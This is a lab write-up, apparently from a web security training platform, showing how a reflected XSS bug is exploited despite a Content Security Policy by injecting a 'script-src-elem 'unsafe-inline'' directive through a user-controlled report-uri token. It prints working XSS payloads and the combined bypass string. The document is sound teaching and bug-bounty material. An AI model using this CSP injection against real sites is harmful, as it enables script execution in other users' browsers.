## Lab Information

- **Type:** Reflected XSS
    
- **Protection:** Content Security Policy (CSP)
    
- **Vulnerability:** Reflected XSS
    
- **Technique:** CSP injection / CSP bypass
    
- **Goal:** Execute:
    
    ```javascript
    alert(1)
    ```
    

---

# 1. Lab Description

The application contains a reflected XSS vulnerability, but a Content Security Policy prevents normal JavaScript execution.

The goal is to:

```text
Find reflected XSS
        ↓
Understand CSP
        ↓
Find a CSP injection point
        ↓
Modify the effective CSP
        ↓
Allow inline scripts
        ↓
Execute alert(1)
```

---

# 2. Identify the Reflected XSS

I tested the search functionality.

The input was reflected directly into the HTML:

```html
<h1>0 search results for '<svg onload=alert(1)>'</h1>
```

This confirmed that the search parameter is reflected in an HTML context.

I then tested:

```html
<script>alert(1)</script>
```

The payload was reflected, but JavaScript execution was blocked.

---

# 3. Inspect the CSP

The response contained:

```http
Content-Security-Policy: default-src 'self'; object-src 'none'; script-src 'self'; style-src 'self'; report-uri /csp-report?token=
```

The important directive is:

```text
script-src 'self'
```

This means JavaScript is normally only allowed from the same origin.

Therefore:

```html
<script>alert(1)</script>
```

is blocked because it is an inline script.

---

# 4. CSP Directives

The CSP contains:

```text
default-src 'self'
object-src 'none'
script-src 'self'
style-src 'self'
report-uri /csp-report?token=
```

### `default-src 'self'`

The default resource policy allows resources from the same origin.

### `object-src 'none'`

Blocks:

```html
<object>
<embed>
<applet>
```

### `script-src 'self'`

Allows scripts from the same origin but blocks normal inline JavaScript.

For example:

```html
<script>alert(1)</script>
```

is blocked.

### `style-src 'self'`

Restricts stylesheets to the same origin.

### `report-uri`

The browser sends CSP violation reports to:

```text
/csp-report?token=
```

The important discovery was that the `token` parameter is reflected into the CSP.

---

# 5. Find the CSP Injection Point

The CSP contains:

```text
report-uri /csp-report?token=
```

I discovered that the `token` parameter can be controlled.

Therefore, I can append a new CSP directive through the parameter.

The injection was:

```text
;script-src-elem 'unsafe-inline'
```

The semicolon:

```text
;
```

ends the existing directive/value and starts a new CSP directive.

---

# 6. `script-src-elem`

The injected directive was:

```text
script-src-elem 'unsafe-inline'
```

This allows inline `<script>` elements.

Therefore, instead of CSP enforcing:

```text
script-src 'self'
```

against the inline `<script>`, the additional directive changes the policy for script elements.

Conceptually:

```text
Original CSP
    ↓
script-src 'self'
    ↓
Inline <script> blocked

Injected directive
    ↓
script-src-elem 'unsafe-inline'
    ↓
Inline <script> allowed
```

---

# 7. Final Payload

The reflected XSS payload was:

```html
<script>alert(1)</script>
```

The CSP injection was:

```text
;script-src-elem 'unsafe-inline'
```

Combined:

```text
<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'
```

This successfully solved the lab.

---

# 8. Attack Flow

```text
Search parameter
       ↓
<script>alert(1)</script>
       ↓
Reflected into HTML
       ↓
CSP blocks inline script
       ↓
Inspect CSP
       ↓
Find report-uri?token=
       ↓
token is controllable
       ↓
Inject:
;script-src-elem 'unsafe-inline'
       ↓
Inline scripts allowed
       ↓
<script>alert(1)</script>
       ↓
alert(1)
       ↓
Lab solved
```

---

# 9. Why the Original Payload Failed

Without the CSP bypass:

```html
<script>alert(1)</script>
```

the browser sees:

```text
script-src 'self'
```

and blocks the inline script.

So:

```text
XSS reflection      ✅
JavaScript execution ❌
```

After injecting:

```text
script-src-elem 'unsafe-inline'
```

the result becomes:

```text
XSS reflection      ✅
JavaScript execution ✅
```

---

# 10. Missing Directives

I also noticed that the CSP does not explicitly define:

```text
img-src
connect-src
frame-src
form-action
base-uri
```

However, their absence **does not automatically mean they are vulnerable**.

For many fetch directives, the browser falls back to:

```text
default-src 'self'
```

The important vulnerability in this lab was not `img-src`.

The actual CSP bypass came from the controllable:

```text
report-uri?token=
```

parameter.

---

# 11. Important Bug Bounty Lesson

When testing CSP, don't only inspect the directives.

Also inspect whether **CSP values themselves can be influenced by user input**.

For example:

```http
Content-Security-Policy:
...
report-uri /csp-report?token=USER_INPUT
```

If attacker-controlled input can modify the resulting CSP, investigate whether you can inject a new directive such as:

```text
;script-src-elem 'unsafe-inline'
```

This can potentially turn:

```text
CSP-protected XSS
```

into:

```text
Executable XSS
```

---

# Final Notes

### Reflection

```html
<script>alert(1)</script>
```

### CSP injection

```text
;script-src-elem 'unsafe-inline'
```

### Combined

```text
<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'
```

### Core vulnerability chain

```text
Reflected XSS
     +
User-controlled CSP parameter
     ↓
CSP injection
     ↓
script-src-elem 'unsafe-inline'
     ↓
CSP bypass
     ↓
alert(1)
```

## Key Takeaway

**CSP itself may be strong, but if an attacker can influence the CSP policy, the policy can potentially become the attack surface.**

Always inspect:

```text
CSP headers
↓
report-uri / report-to
↓
parameters reflected into CSP
↓
CSP directive injection
↓
effective policy in the browser
```